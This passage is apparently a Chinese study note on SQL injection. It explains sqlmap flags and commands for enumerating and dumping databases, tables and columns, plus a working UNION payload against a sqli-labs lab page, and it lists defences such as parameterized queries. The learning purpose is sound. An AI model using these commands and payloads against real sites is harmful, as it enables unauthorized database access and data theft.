或者使用从文件中加载代理列表,如下
--proxy-file=proxy.txt   不知道文件路径可以进行拖拽到命令窗口

--random-agent
添加随机ua头

-p 指定的内容测试
例如-p id

--level 1
探测等级测试

-flush-session
清除缓存记录

--cookie="yourcookie"
携带cookie值进行测试，适用于登录后的sql测试

--technique=B
指定注入的方法，可以组合使用BTE

--time-sec=1
时间盲注可以修改指定的延迟时间，如果测试慢就可以添加这个参数

--tamper=脚本名称
自主选择注入的模块脚本

-v 1
有6级
显示详细等级，用于分析
```

> 💡 大写字母是指定数据库，小写是爆破猜解

| **Level** | **测试范围说明**                                           |
| --------- | ---------------------------------------------------- |
| **1**     | 仅测试 **URL 查询参数**（即 `?id=1` 中的 `id`）                  |
| **2**     | 在 Level 1 基础上，增加测试 **POST 请求体中的参数**（如表单字段）           |
| **3**     | 在 Level 2 基础上，增加测试 **HTTP Cookie 头中的参数**             |
| **4**     | 在 Level 3 基础上，增加测试 **HTTP User-Agent 和 Referer 请求头** |
| **5**     | 在 Level 4 基础上，**额外测试 Host 头**（可能触发更复杂的注入点）           |

| **注入类型** | **英文名**             | **对应参数****`-t`****/****`--technique`****的字母** |
| -------- | ------------------- | --------------------------------------------- |
| 布尔盲注     | Boolean-based blind | `B`                                           |
| 时间盲注     | Time-based blind    | `T`                                           |
| 报错注入     | Error-based         | `E`                                           |
| 联合查询注入   | UNION query         | `U`                                           |
| 堆叠查询注入   | Stacked queries     | `S`                                           |

### 基础扫描

```javascript
sqlmap -u "注入地址" --level=1 --risk=1
```

- `u`：指定目标URL。
- `-level`：设置检测级别（1-5），级别越高，检测的测试用例越多，但扫描时间也会相应增加。
- `-risk`：设置风险级别（1-3），风险级别越高，SqlMap执行的测试用例越具有破坏性，可能对目标系统造成影响。

### 枚举获取数据库

```javascript
sqlmap -u "注入地址" --dbs
```

• `--dbs`：枚举目标系统上的所有数据库。

### 获取指定数据库名、数据库表

```javascript
sqlmap -u "注入地址" -D "指定数据库名" --tables
```

- `D`：指定要枚举的数据库名。
- `-tables`：枚举指定数据库中的所有表。

```javascript
-u 指定目标URL (可以是http协议也可以是https协议)

-d 连接数据库

--dbs 列出所有的数据库

--current-db 列出当前数据库

--tables 列出当前的表

--columns 列出当前的列

-D 选择使用哪个数据库

-T 选择使用哪个表

-C 选择使用哪个列

--dump 获取字段中的数据

--batch 自动选择yes

--smart 启发式快速判断，节约浪费时间

--forms 尝试使用post注入

-r 加载文件中的HTTP请求（本地保存的请求包txt文件）

-l 加载文件中的HTTP请求（本地保存的请求包日志文件）

-g 自动获取Google搜索的前一百个结果，对有GET参数的URL测试

-o 开启所有默认性能优化

--tamper 调用脚本进行注入

-v 指定sqlmap的回显等级

--delay 设置多久访问一次

--os-shell 获取主机shell，一般不太好用，因为没权限

-m 批量操作

-c 指定配置文件，会按照该配置文件执行动作

-data data指定的数据会当做post数据提交

-timeout 设定超时时间

--level 设置注入探测等级

--risk 风险等级

--identify-waf 检测防火墙类型

--param-del="分割符" 设置参数的分割符

--skip-urlencode 不进行url编码

--keep-alive 设置持久连接，加快探测速度

--null-connection 检索没有body响应的内容，多用于盲注

--thread 最大为10 设置多线程
```

## sql注入防御

- 采用**参数化查询 / 预编译语句**，从根源避免 SQL 拼接。
- 对用户输入进行**白名单校验**与**危险字符过滤**。
- 数据库账号使用**最小权限**，禁止高权限连接。
- 部署 WAF 规则拦截 union、select、单引号等注入特征。
- 关闭数据库错误回显，避免信息泄露。

## 思考

information_schema相当于一个目录

注入的时候要查询其他数据库的数据就要带上它的路径来自哪里

> 💡 table_name from information_schema.tables where table_schema=‘security’
> 列名 form 表名 where 筛选的条件
>
> - table_name是要查询的列名
>
> - from information_schema.tables是所在列的表名
>
> - where table_schema=‘security’是筛选满足的条件

为什么是table_name这个名称呢，因为information_schema.tables这张表里有一个列名叫table_name，它存放的数据是所有的表名

.点代表着层级关系，类似于文件中的/，比如：数据库名.数据表名

where table_schema=database()，database()加这个是只找当前数据表，就是后台默认设置的数据库

    • `database()` 是 SQL 中的一个内置函数，作用是**返回当前会话正在使用的数据库名称**（也就是你连接数据库后默认操作的那个数据库，通常是后台代码中指定的业务数据库）。

sql中使用()会优先执行括号的内容

> 💡 ?id=0 union select 1,(select group_concat(column_name) from information_schema.columns where table_schema=’secunty’ and table_name=’users’),3—+
> 意思：联合查询，先把前面的回显返回空结果，才能回显后面的联合注入语句，()会优先执行查询，group_concat是把所有内容显示在一行上，column_name这个是查询列名，也就是查询所有列名并显示在一行上。information_schema.columns是要查询列的目录位置，加上where是筛选出限定条件的内容，这里是筛选出table_schema列中有值为’secunty’和table_name列中有值为‘users’的内容，只有符合这两个条件的才会显示出来

**`http://sql:4487/Less-1/?id=1"'--+`**为什么单引号里面包裹着双引号能正常执行语句

> 💡 因为在闭合中，双引号并没有被当成逻辑语句处理，
> 只有单引号的闭合是闭合语句，双引号被当成了普通字符串处理
> ai的回答：
> 而是因为双引号在单引号字符串内部被当作普通字符，
> 不影响单引号的成对闭合。只要左右边界的引号类型一致且成对，
> 内部出现其他类型的引号时，数据库会将其视为字符串内容，而非边界符，因此不会导致语法错误。

为什么length查询长度不用在里面加上select

> 💡 在布尔盲注中，用 `length()` 查询长度时是否需要加 `select`，取决于**目标数据的获取方式**。其实并非绝对 “不用加”，而是当目标数据可以通过**内置函数直接获取**时，无需额外的 `select` 子查询；如果需要从表中查询数据（如表名、列名），则必须配合 `select`。
> **直接使用内置函数获取数据（无需** **`select`****）**
>
> MySQL 提供了一些直接返回数据库元信息的内置函数，例如：
>
> - `database()`：直接返回当前数据库名；
>
> - `user()`：直接返回当前数据库用户；
>
> - `version()`：直接返回数据库版本。

注入的优先级

> 💡 优先选union联合注入>报错注入>布尔盲注>时间注入

## 学习资源

[SQL 注入基础与实战课程（Bilibili）](https://www.bilibili.com/video/BV1c34y1h7So?spm_id_from=333.788.videopod.episodes&vd_source=48f7e346b7e933c98e62ff56e5b3987e&p=3)

[SQL 注入补充课程（Bilibili）](https://www.bilibili.com/video/BV1y5DKYsEaY/?spm_id_from=333.337.search-card.all.click&vd_source=48f7e346b7e933c98e62ff56e5b3987e)
